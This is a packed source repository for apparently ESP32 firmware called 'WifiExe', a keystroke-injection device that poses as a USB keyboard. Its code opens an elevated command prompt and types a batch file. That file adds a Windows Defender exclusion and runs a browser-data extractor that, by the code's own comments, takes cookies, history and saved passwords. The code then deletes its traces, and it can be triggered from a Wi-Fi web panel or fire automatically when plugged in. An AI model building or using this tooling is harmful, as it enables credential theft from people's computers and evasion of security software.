This file is a merged representation of a subset of the codebase, containing specifically included files, combined into a single document by Repomix.

# File Summary

## Purpose
This file contains a packed representation of a subset of the repository's contents that is considered the most important context.
It is designed to be easily consumable by AI systems for analysis, code review,
or other automated processes.

## File Format
The content is organized as follows:
1. This summary section
2. Repository information
3. Directory structure
4. Repository files (if enabled)
5. Multiple file entries, each consisting of:
  a. A header with the file path (## File: path/to/file)
  b. The full contents of the file in a code block

## Usage Guidelines
- This file should be treated as read-only. Any changes should be made to the
  original repository files, not this packed version.
- When processing this file, use the file path to distinguish
  between different files in the repository.
- Be aware that this file may contain sensitive information. Handle it with
  the same level of security as you would the original repository.

## Notes
- Some files may have been excluded based on .gitignore rules and Repomix's configuration
- Binary files are not included in this packed representation. Please refer to the Repository Structure section for a complete list of file paths, including binary files
- Only files matching these patterns are included: src/main.cpp, src/components/wifi_server.cpp, src/components/wifi_server.h, src/components/exescript.cpp, src/components/exescript.h, platformio.ini
- Files matching patterns in .gitignore are excluded
- Files matching default ignore patterns are excluded
- Files are sorted by Git change count (files with more changes are at the bottom)

# Directory Structure
```
src/
  components/
    exescript.cpp
    exescript.h
    wifi_server.cpp
    wifi_server.h
  main.cpp
platformio.ini
```

# Files

## File: src/components/exescript.h
```c
// exescript.h
#ifndef EXESCRIPT_H
#define EXESCRIPT_H

#include "USB.h"
#include "USBHIDKeyboard.h"

#include "rgb_control.h"

struct TaskParameters
{
    const char *str;
    int del; // Remove the const qualifier
    bool enter;

    // Constructor to initialize members
    TaskParameters(const char *s, int d, bool e) : str(s), del(d), enter(e) {}
};

extern USBHIDKeyboard Keyboard;
extern bool check_delay;

// Function declarations
void setup_usb();
void open_elevated_cmd();
void clear_trace();
void payload();
void write(const char *str, const int del, bool e);
void write_task(const char *str, const int del, bool);

#endif
```

## File: src/components/wifi_server.h
```c
#ifndef WIFI_SERVER_H
#define WIFI_SERVER_H

#include <WebServer.h>

extern WebServer server;

void setup_WiFi();

#endif
```

## File: src/components/exescript.cpp
```cpp
#include "exescript.h"

USBHIDKeyboard Keyboard;
TaskParameters task_params(" ", 5, false);
SemaphoreHandle_t write_complete_semaphore;
TaskHandle_t write_task_handle = nullptr;

// Actual Task Function
void write_task_wrapper(void *parameters)
{
    while (true)
    {
        // Wait to be resumed
        vTaskSuspend(NULL);

        vTaskDelay(pdMS_TO_TICKS(10));
        write(task_params.str, task_params.del, task_params.enter);

        // Signal completion
        xSemaphoreGive(write_complete_semaphore);
    }
}

// Initialise the Writing Task
void create_write_task()
{
    xTaskCreatePinnedToCore(
        write_task_wrapper,
        "write_task_name",
        14000, // Keeping big stack size to prevent crashes
        nullptr,
        configMAX_PRIORITIES - 1, // Max Priority
        &write_task_handle,       // Task handle
        1                         // Pinned to Core 1
    );
}

void write_task(const char *str, const int del, bool enter = false)
{
    task_params.str = str;
    task_params.del = del;
    task_params.enter = enter;

    led_blink(0, 255, 255, true);

    // Resume Task if handle is available
    if (write_task_handle != nullptr)
    {
        vTaskResume(write_task_handle);
    }

    // Wait for the writing task t  o complete
    if (xSemaphoreTake(write_complete_semaphore, portMAX_DELAY) == pdTRUE)
    {
        led_idle(1, 1, 1);
    }
}

// Count string length
int count_len(const char *str)
{
    int len = 0;
    while (*str != '\0')
    {
        len++;
        str++;
    }
    return len;
}

void write(const char *str, const int del, bool enter)
{
    int len = count_len(str);
    for (int i = 0; i < len; i++)
    {
        Keyboard.write(str[i]);
        vTaskDelay(pdMS_TO_TICKS(del)); // Adjust the delay as needed
    }
    if (enter)
    {
        Keyboard.write(KEY_RETURN);
    }
}

// Press WIN+R, open cmd, say hello world
void open_elevated_cmd()
{
    Keyboard.pressRaw(0xE3); // WINDOWS KEY
    Keyboard.pressRaw(0x15); // R KEY
    Keyboard.releaseAll();
    delay(1000);
    write_task(R"(powershell -command "Start-Process cmd.exe -Verb RunAs")", 30, true);
    delay(1000);
    Keyboard.releaseAll();
    delay(1000);
    Keyboard.write(KEY_LEFT_ARROW);
    delay(1000);
    Keyboard.write(KEY_RETURN);
    delay(1000);
}

// Remove traces from 'C:\Windows\Temp\'
void clear_trace()
{
    open_elevated_cmd();
    delay(100);
    write_task("CD ..", 5, true);
    write_task(R"(powershell -Command "Remove-Item 'C:/Windows/Temp/temp*' -Recurse -Force")", 5, true);
    delay(2000);
    write_task("exit", 5, true);
}

// Open Elevated Command Prompt, create a batch file
// Note - This code adds the filename to exception of Windows Defender List
void payload()
{
    open_elevated_cmd();
    const char start[] = R"(CD /d C:/Windows/Temp
mkdir temp
cd temp
rem/ > execute.bat
notepad execute.bat
)";
    write_task(start, 30, true);
    delay(2000);
    const char data[] = R"(@echo off
setlocal enabledelayedexpansion
TIMEOUT /t 10 /nobreak
powershell -Command Add-MpPreference -ExclusionPath "D:\hack-browser-data.exe"
for %%d in (A B C D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
if exist "%%d:\" (
    if exist "%%d:\find_temp_check.txt" (
            echo "find_temp_check.txt" found in %%d:\
        cd /d "%%d:\"
            hack-browser-data.exe  
        ) 
    )
)
powershell -Command "Remove-Item 'C:/Windows/Temp/temp*' -Recurse -Force
TIMEOUT /t 3 /nobreak
exit
)";
    write_task(data, 15, false);
    delay(1000);
    Keyboard.press(KEY_LEFT_CTRL);
    Keyboard.write('s'); // save the file
    Keyboard.release('s');
    Keyboard.press('w'); // remove notepad traces
    Keyboard.releaseAll();
    delay(800);
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press(KEY_F4);
    Keyboard.releaseAll();
    delay(1200);
    Keyboard.write(KEY_RETURN);
    delay(2000);
}

// Initialize USB connection
void setup_usb()
{
    if (USB.begin())
    {
        delay(200); // Give it time to start
        Keyboard.begin();
        write_complete_semaphore = xSemaphoreCreateBinary();
        delay(200);
        create_write_task();
        delay(50);
    }
}
```

## File: src/components/wifi_server.cpp
```cpp
#include <Arduino.h>
#include <WiFi.h>
#include <FS.h>
#include "web_content.h"
#include "exescript.h"
#include <LittleFS.h>

#include "wifi_server.h"

// Change the ssid and password to desired value
const char *ssid = "WifiExe";
const char *password = "password";

WebServer server(80); // Use port 80
String fileContent;   // Store content of files
bool check_delay = false;

// Encode string for use in URL parameters
String urlEncode(const String &input)
{
    String encoded = "";
    char bufHex[4];
    char c;

    for (size_t i = 0; i < input.length(); i++)
    {
        c = input.charAt(i);
        if (isalnum(c))
        {
            encoded += c;
        }
        else
        {
            sprintf(bufHex, "%%%02X", c);
            encoded += bufHex;
        }
    }
    return encoded;
}

// Decode URL-encoded string back to originl format
String urlDecode(const String &input)
{
    String decoded = "";
    char c;
    int i, j;
    for (i = 0; i < input.length(); i++)
    {
        if (input.charAt(i) == '%')
        {
            sscanf(input.substring(i + 1, i + 3).c_str(), "%x", &j);
            c = static_cast<char>(j);
            decoded += c;
            i += 2;
        }
        else if (input.charAt(i) == '+')
        {
            decoded += ' ';
        }
        else
        {
            decoded += input.charAt(i);
        }
    }
    return decoded;
}

// Encode special characters in HTML to prevent parsing errors
String htmlEscape(const String &input)
{
    String escaped = input;
    escaped.replace("&", "&amp;");
    escaped.replace("<", "&lt;");
    escaped.replace(">", "&gt;");
    escaped.replace("\"", "&quot;");
    escaped.replace("'", "&#39;");
    return escaped;
}

// Handle Folder Requests
// Disply Contents with links for navigation
void handleFolderRequest(const String &folderPath)
{
    String decodedFolderPath = urlDecode(folderPath);
    String folderStructure;
    File folder = LittleFS.open(decodedFolderPath);
    if (!folder || !folder.isDirectory()) // If not found, return 404 error
    {
        server.send(404, "text/plain", "Folder not found");
        return;
    }

    // Iterate through each file and subfolers
    while (File entry = folder.openNextFile())
    {
        if (entry.isDirectory())
        {
            String subfolderPath = decodedFolderPath + "/" + entry.name();
            folderStructure += "<a href=\"/folder?path=" + urlEncode(subfolderPath) + "\">";
            folderStructure += htmlEscape(entry.name());
            folderStructure += "/</a><br>";
        }
        else
        {
            // If a file, create link to it's contents
            String filePath = decodedFolderPath + "/" + entry.name();
            folderStructure += "<a href=\"/file?path=" + urlEncode(filePath) + "\">";
            folderStructure += htmlEscape(entry.name());
            folderStructure += "</a><br>";
        }
        entry.close();
    }
    folder.close();

    // Send response
    char buffer[4096];
    snprintf(buffer, sizeof(buffer), folderViewHTML, cssStyles, folderStructure.c_str());
    server.send(200, "text/html", buffer);
}

// Display File Contents
void handleFileRequest(const String &filePath)
{
    String decodedFilePath = urlDecode(filePath);
    File file = LittleFS.open(decodedFilePath);
    if (!file || file.isDirectory()) // If not found, return 404 error
    {
        server.send(404, "text/plain", "File not found");
        return;
    }

    fileContent = "";

    // Store contents
    while (file.available())
    {
        fileContent += (char)file.read();
    }
    file.close();

    String escapedContent = htmlEscape(fileContent);

    // Send response
    char buffer[4096];
    snprintf(buffer, sizeof(buffer), fileViewHTML, cssStyles, escapedContent.c_str());
    server.send(200, "text/html", buffer);
}

// Start writing file content
// Needs optimization, may not work as intended
void handleExecuteFileRequest()
{
    open_elevated_cmd();
    write("CD /d C:/Windows/Temp", 10, true);
    write("mkdir temp", 10, true);
    write("cd temp", 10, true);
    write("rem/ > temp.bat", 10, true);
    write("notepad temp.bat", 10, true);
    Keyboard.releaseAll();
    delay(2000);
    write_task(fileContent.c_str(), 20, false);
    delay(1000);
    Keyboard.press(KEY_LEFT_CTRL);
    Keyboard.write('s'); // save the file
    Keyboard.release('s');
    Keyboard.press('w'); // remove notepad traces
    Keyboard.releaseAll();
    delay(500);
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press(KEY_F4);
    Keyboard.releaseAll();
    delay(1000);
    Keyboard.write(KEY_RETURN);
    delay(1000);
    write("cls", 10, true);
    write("temp.bat", 5, true);
}

// Restart ESP32
void handleRestartRequest()
{
    Keyboard.end();
}

// Extract browser cookies, history and passwords
// Save the data to /sd/results/
void handlePayloadRequest()
{
    char buffer[4096];
    snprintf(buffer, sizeof(buffer), redirectToRoot, cssStyles);
    // Go back to home page after completion of extraction
    server.send(200, "text/html", buffer);
    delay(1000);
    payload();
    write("cls", 10, 1);
    write("execute.bat", 5, 1);
    delay(2000);
    check_delay = true;
}

void handleClearTraceRequest()
{
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
    clear_trace();
}

// Handle root directory request
void handleRootRequest()
{
    char buffer[4096];
    snprintf(buffer, sizeof(buffer), rootViewHTML, cssStyles);
    server.send(200, "text/html", buffer);
}

// Start wifiAP and web server at 192.168.4.1
void setup_WiFi()
{
    WiFi.softAP(ssid, password);
    delay(100);

    server.on("/", handleRootRequest);
    server.on("/folder", []()
              {
        String path = server.arg("path");
        handleFolderRequest(path); });
    server.on("/file", []()
              {
        String path = server.arg("path");
        handleFileRequest(path); });
    server.on("/execute_function", HTTP_POST, handleExecuteFileRequest);
    server.on("/payload", handlePayloadRequest);
    server.on("/restart", handleRestartRequest);
    server.on("/clear_trace", handleClearTraceRequest);
    server.onNotFound([]()
                      { server.send(404, "text/plain", "Not found"); });

    server.begin();
}
```

## File: platformio.ini
```ini
[env:esp32-s3-devkitc1-n16r8]
platform = espressif32
board = esp32-s3-devkitc-1
framework = arduino

; --- N16R8 Hardware Configuration ---
board_build.arduino.memory_type = qio_opi
board_build.flash_mode = qio
board_build.psram_type = opi
board_upload.flash_size = 16MB
board_upload.maximum_size = 16777216

; --- Filesystem & Partitioning for LittleFS ---
board_build.filesystem = littlefs
board_build.partitions = default_16MB.csv

; --- Build Flags ---
build_flags =
    -DBOARD_HAS_PSRAM
    -DARDUINO_USB_MODE=1
    -DARDUINO_USB_CDC_ON_BOOT=1

; --- Upload/Monitor Ports (uncomment and set yours) ---
; upload_port = COM3
; monitor_port = COM3
```

## File: src/main.cpp
```cpp
#include <Arduino.h>
#include <LittleFS.h>
#include <Preferences.h>
#include <USBHIDKeyboard.h>
#include "rgb.h"
#include "usb.h"
#include "wifi_server.h"
#include "payload_engine.h"

USBHIDKeyboard Keyboard;
Preferences prefs;

static void run_armed_payload() {
    prefs.begin("wifiexe", true);
    bool armed = prefs.getBool("armed", false);
    prefs.end();
    if (!armed) return;

    // Wait for USB host to fully mount before typing
    while (!tud_mounted()) { delay(10); }
    g_usb_mount_time = millis();

    HostOS os = detect_os();
    Serial.printf("[+] Detected OS: %d\n", os);
    execute_payload_for_os(os);
}

void setup() {
    Serial.begin(115200);

    // Mount LittleFS (format on first use)
    if (!LittleFS.begin(true)) {
        Serial.println("LittleFS mount failed");
    } else {
        Serial.println("LittleFS mounted");
    }

    payload_engine_init();
    rgb_init();
    setup_usb();
    setup_WiFi();

    // Fire immediately if armed
    run_armed_payload();
}

void loop() {
    delay(1000);
}
```
